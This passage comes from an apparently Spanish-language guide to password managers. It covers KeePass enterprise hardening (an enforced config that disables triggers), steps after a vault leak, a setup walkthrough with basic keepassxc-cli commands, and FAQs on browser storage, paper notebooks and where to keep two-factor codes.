Para una empresa se añaden KeePass 2.54 o posterior en todas partes, una lista de extensiones permitidas en el navegador, usuarios sin derechos de administrador y una búsqueda periódica de `.kdbx` en los recursos compartidos. Los triggers se pueden desactivar para todos con el [archivo de configuración impuesto](https://keepass.info/help/kb/config_enf.html), `KeePass.config.enforced.xml`, en la carpeta del programa:

```xml
<?xml version="1.0" encoding="utf-8"?>
<Configuration xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema">
  <Application>
    <TriggerSystem>
      <Enabled>false</Enabled>
    </TriggerSystem>
  </Application>
</Configuration>
```

Si una bóveda ya se ha filtrado, cambiar la contraseña maestra **no basta**: quien tiene la copia antigua la ataca con la contraseña antigua. Hay que cambiar las contraseñas que contiene, empezando por el correo, la banca y la administración. El resto del trabajo está en la guía de brecha de datos.

## Cómo empezar a usar un gestor de contraseñas, paso a paso

No tienes que pasarlo todo el primer día: empieza por las cuentas que importan.

1. **Elige uno** con la tabla de arriba y descárgalo desde la web oficial.
2. **Crea la contraseña maestra** con seis palabras al azar. Escríbela en un papel y guárdalo en un cajón seguro hasta que la sepas de memoria.
3. **Prepara la recuperación** y activa la verificación en dos pasos.
4. **Instala la app y la extensión** en el móvil y el ordenador, y configura el bloqueo automático.
5. **Importa las contraseñas del navegador.** El archivo exportado (CSV) va en claro: impórtalo, luego bórralo y vacía la papelera.
6. **Cambia las contraseñas importantes**: primero el correo, luego la banca, las redes sociales y las tiendas con la tarjeta guardada. Haz que el gestor las genere de 20 caracteres.
7. **Desactiva el guardado en el navegador**, para no tener dos bóvedas distintas.
8. **Ajusta los demás sitios** a medida que entres en ellos.

Con KeePassXC también puedes dar los primeros pasos desde la terminal:

```bash
# Seis palabras al azar para la contraseña maestra
keepassxc-cli diceware -W 6
# Crea la bóveda y pide la contraseña
keepassxc-cli db-create -p Vault.kdbx
# Añade una cuenta con una contraseña generada de 24 caracteres
keepassxc-cli add -u james.miller --url https://intranet.example -g -L 24 Vault.kdbx Intranet
# Muestra el tipo de protección y el número de contraseñas débiles
keepassxc-cli db-info Vault.kdbx
```

En nuestra prueba con la versión 2.7.6, `db-create` usó la KDF basada en AES con un millón de vueltas. Si quieres Argon2, más resistente a las tarjetas gráficas, crea la bóveda desde la interfaz y revisa los ajustes de cifrado.

## Preguntas frecuentes sobre gestores de contraseñas

### ¿Es mejor el navegador o un programa aparte?

Depende. El navegador sirve de maravilla si lo tienes actualizado, bloqueas el dispositivo y usas siempre el mismo ecosistema. Un programa aparte es mejor con dispositivos distintos, contraseñas que compartir o un trabajo en el que el usuario de Windows es un objetivo, porque tiene su propia contraseña y su propio bloqueo.

### ¿Se pueden apuntar las contraseñas en una libreta?

Sí, es menos absurdo de lo que parece. Una libreta no se roba por Internet. Se pierde, se quema o la lee quien entra en casa, y no te avisa si la página es falsa. Es aceptable para quien no usa un programa, siempre que las contraseñas sean distintas y la libreta esté guardada en casa, lejos del ordenador. No escribas «contraseña del banco»: usa una pista que solo entiendas tú.

### ¿Los códigos de verificación deben ir en la misma bóveda?

Pueden guardarse ahí: es cómodo y sigue siendo mucho mejor que no tenerlos. Pero quien abre la bóveda tiene la contraseña y el código juntos. Para el correo, la banca y el propio gestor, mantén el segundo factor fuera: una llave física o una app aparte.

## Fuentes

- [NCSC: qué opina sobre los gestores de contraseñas](https://www.ncsc.gov.uk/blog-post/what-does-ncsc-think-password-managers)
- [NVD: CVE-2023-32784, contraseña maestra de KeePass en memoria](https://nvd.nist.gov/vuln/detail/CVE-2023-32784)
- [Hashcat: tipos de hash, con la prueba de HackITA sobre bóvedas de ejemplo](https://hashcat.net/wiki/doku.php?id=example_hashes)
